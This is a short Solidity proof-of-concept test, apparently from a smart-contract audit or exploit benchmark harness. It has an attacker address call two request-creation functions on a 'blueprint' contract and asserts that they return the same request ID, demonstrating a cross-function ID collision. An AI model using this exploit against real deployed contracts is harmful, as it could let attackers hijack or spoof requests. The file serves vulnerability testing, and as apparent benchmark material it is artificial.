// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        bytes32 pidProposal = keccak256("proposal-project");
        bytes32 pidDeployment = keccak256("deployment-project");
        string memory base64 = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL = "https://example.com";

        vm.startPrank(attacker);
        bytes32 proposalReq = blueprint.createProjectIDAndProposalRequest(pidProposal, base64, serverURL);
        bytes32 deploymentReq = blueprint.createProjectIDAndDeploymentRequest(pidDeployment, base64, serverURL);
        vm.stopPrank();

        assertEq(proposalReq, deploymentReq, "cross-function requestID collision");
    }
}
